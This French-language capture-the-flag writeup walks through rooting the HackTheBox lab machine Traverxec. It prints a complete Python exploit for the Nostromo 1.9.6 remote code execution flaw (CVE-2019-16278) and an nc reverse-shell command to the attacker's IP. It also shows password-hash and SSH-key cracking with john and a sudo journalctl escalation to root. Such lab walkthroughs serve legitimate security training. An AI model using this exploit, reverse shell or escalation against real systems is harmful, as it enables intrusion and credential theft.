---
description: >-
  Traverxec HackTheBox Easy Linux machine writeup covering Nostromo exploitation, abusing Nostromo HomeDirs Configuration, and Exploiting Journalctl (privilege escalation), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Traverxec HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/217" %}

{% hint style="warning" %}
**Skills:**

* Nostromo Exploitation
* Abusing Nostromo HomeDirs Configuration
* Exploiting Journalctl (Privilege Escalation)
{% endhint %}

## Reconnaissance <a href="#reconnaissance" id="reconnaissance"></a>

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2403).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2404).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- -sS --open -vvv -n -Pn --min-rate 5000 10.10.10.165 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2405).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard.

<figure><img src="../../../.gitbook/assets/image (2406).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

<figure><img src="../../../.gitbook/assets/image (2407).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/{80C4E6F1-B1A0-447E-AC4C-4F918462D536}.png" alt="" width="563"><figcaption></figcaption></figure>

## Port 80:

<figure><img src="../../../.gitbook/assets/{7EF12D3E-13E3-4CF6-8359-89892C20D858}.png" alt=""><figcaption></figcaption></figure>

En utilisant `whatweb`, on identifie la version 1.9.6 de Nostromo :

<figure><img src="../../../.gitbook/assets/image (2409).png" alt=""><figcaption></figcaption></figure>

## Nostromo Exploitation

**Recherche d’Exploit** : Sur `searchploit`, trouve un exploit RCE pour Nostromo 1.9.6 (CVE-2019-16278).

<figure><img src="../../../.gitbook/assets/image (2408).png" alt="" width="563"><figcaption></figcaption></figure>

Télécharge le script sur GitHub.

{% embed url="https://github.com/aN0mad/CVE-2019-16278-Nostromo_1.9.6-RCE" %}

**Exécution du Script** : Utilise le script suivant pour exécuter des commandes sur le serveur

```python
import argparse
import socket

# Setup Argparse
parser = argparse.ArgumentParser(description="Exploit for CVE-2019-16278 - Nostromo 1.9.6 RCE")
parser.add_argument("-t", "--target", help="Remote host to target")
parser.add_argument("-p", "--port", help="Remote port to target")
parser.add_argument("-c", "--command", help="Command to execute on the server")
parser.add_argument("-b", "--bytes", help="The number of bytes to receive back in the response")

# Define and assign the variables
args = parser.parse_args()
TARGET = args.target
PORT = int(args.port)
COMMAND = args.command
BYTES = args.bytes

if BYTES is None:
    BYTES = 4096
else:
    BYTES = int(BYTES)

URL = "/.%0d./.%0d./.%0d./.%0d./bin/sh HTTP/1.0"

# Build and encode the payload
payload = (f"POST {URL}\r\n"
           "Content-Length: 1\r\n\r\n"
           f"echo\necho\n{COMMAND} 2>&1").encode()

# Create the socket and send the payload
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET, PORT))
s.send(payload)

# Receive the response and close the socket
print(s.recv(1024).decode())  # Decode the bytes back to string for printing
print(s.recv(BYTES).decode())
s.close()
```

```bash
python exploit.py -t 10.10.10.165 -p 80 -c whoami
```

<figure><img src="../../../.gitbook/assets/image (2410).png" alt="" width="563"><figcaption></figcaption></figure>

**Obtention d’un Reverse Shell**

```bash
python exploit.py -t 10.10.10.165 -p 80 -c bash -c 'nc -e /bin/bash 10.10.14.10 443'
```

```bash
sudo nc -nlvp 443
```

<figure><img src="../../../.gitbook/assets/image (2411).png" alt=""><figcaption></figcaption></figure>

#### Amélioration du Terminal

Pour rendre le terminal interactif :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege Escalation: <a href="#elevation-de-privileges-suid" id="elevation-de-privileges-suid"></a>

**Accès aux Fichiers de Configuration de Nostromo** :

Dans le fichier `nhttpd.conf`, on trouve une directive indiquant un fichier `.htpasswd` dans `/var/nostromo/conf` qui contient des informations d’authentification.

<figure><img src="../../../.gitbook/assets/image (2412).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2413).png" alt="" width="563"><figcaption></figcaption></figure>

`david:$1$e7NfNpNi$A6nCwOTqrNR2oDuIKirRZ/`

**Décryptage du Mot de Passe** :

Utilise `john` pour déchiffrer le mot de passe :

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

`david:Nowonly4me`

<figure><img src="../../../.gitbook/assets/image (2414).png" alt=""><figcaption></figcaption></figure>

### Nostromo HomeDirs Configuration

{% hint style="info" %}
**Contexte :** Nostromo est configuré pour permettre aux utilisateurs d'héberger du contenu web dans un répertoire personnel spécifié, souvent sous la forme `public_www` dans leur répertoire personnel (`/home/[utilisateur]/public_www`). Cette configuration permet aux utilisateurs d'accéder à leurs propres pages via une URL comme `http://traverxec.htb/~[utilisateur]`.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (2415).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2416).png" alt=""><figcaption></figcaption></figure>

En parcourant ce fichier, on découvre également la mention d’un dossier `public_www` comme emplacement par défaut pour le contenu web des utilisateurs.

<figure><img src="../../../.gitbook/assets/image (2417).png" alt=""><figcaption></figcaption></figure>

En accédant à `http://traverxec.htb/~david`, nous trouvons un dossier caché `protected-file-area` contenant un fichier `.tgz`.

<figure><img src="../../../.gitbook/assets/{90879795-388B-44B2-9028-CA16D112CAE2}.png" alt=""><figcaption></figcaption></figure>

**Téléchargement et Extraction du Contenu :**

Télécharge le fichier `backup-ssh-identity-files.tgz` :

<figure><img src="../../../.gitbook/assets/{FF58810F-36FF-466B-A751-D8B121742315}.png" alt=""><figcaption></figcaption></figure>

Extrayons le contenu pour récupérer une clé SSH:

`tar -xzf backup-ssh-identity-files.tgz`

<figure><img src="../../../.gitbook/assets/image (2418).png" alt="" width="563"><figcaption></figcaption></figure>

### **Décryptage de la Clé SSH :**

La clé SSH extraite est protégée par un mot de passe. Nous utilisons `ssh2john` pour convertir la clé au format utilisable par `john` et lançons une attaque par force brute :

<figure><img src="../../../.gitbook/assets/{5368B79E-2E0F-45B7-8896-89E2EADC84F9}.png" alt="" width="371"><figcaption></figcaption></figure>

```bash
ssh2john id_rsa > id_rsa.hash
```

<figure><img src="../../../.gitbook/assets/image (2419).png" alt=""><figcaption></figcaption></figure>

```bash
john -w:/usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt id_rsa.hash
```

<figure><img src="../../../.gitbook/assets/image (2420).png" alt="" width="563"><figcaption></figcaption></figure>

Mot de passe trouvé : `hunter`.

```bash
ssh -i id_rsa david@10.10.10.165
```

<figure><img src="../../../.gitbook/assets/image (2421).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag user.txt

<figure><img src="../../../.gitbook/assets/image (2422).png" alt="" width="563"><figcaption></figcaption></figure>

## Exploiting Journalctl:

{% hint style="info" %}
Nous avons trouvé un script, `server-stats.sh`, dans le répertoire `/bin`. Ce script est configuré pour exécuter la commande `/usr/bin/journalctl` avec des privilèges sudo. Cela signifie que nous pouvons exploiter cette commande pour obtenir des privilèges root
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (1141).png" alt=""><figcaption></figcaption></figure>

**Recherche de Vulnerability dans GTFOBins :**

* En consultant GTFOBins, nous découvrons que `journalctl` peut être utilisé pour élever des privilèges en lançant une commande shell.

{% embed url="https://gtfobins.github.io/gtfobins/journalctl/" %}

<figure><img src="../../../.gitbook/assets/{8538B02D-B4A2-4564-8B19-6F13D68A4D62}.png" alt=""><figcaption></figcaption></figure>

**Conditions d’Exécution :**

Pour déclencher cette exploitation, il faut restreindre la taille de la fenêtre de terminal afin d'activer le mode de pagination `less` dans `journalctl`. Ce mode permet d'exécuter des commandes shell via `!`.

```bash
/usr/bin/sudo /usr/bin/journalctl -n5 -unostromo.service
```

<figure><img src="../../../.gitbook/assets/image (1142).png" alt=""><figcaption></figcaption></figure>

Une fois dans le mode `less`, entre la commande suivante pour obtenir un shell root :

```bash
!/bin/sh
```

<figure><img src="../../../.gitbook/assets/image (1143).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (1144).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{B46E9EDF-28EB-4C14-BBEA-7C138AEEEF6F}.png" alt="" width="518"><figcaption></figcaption></figure>
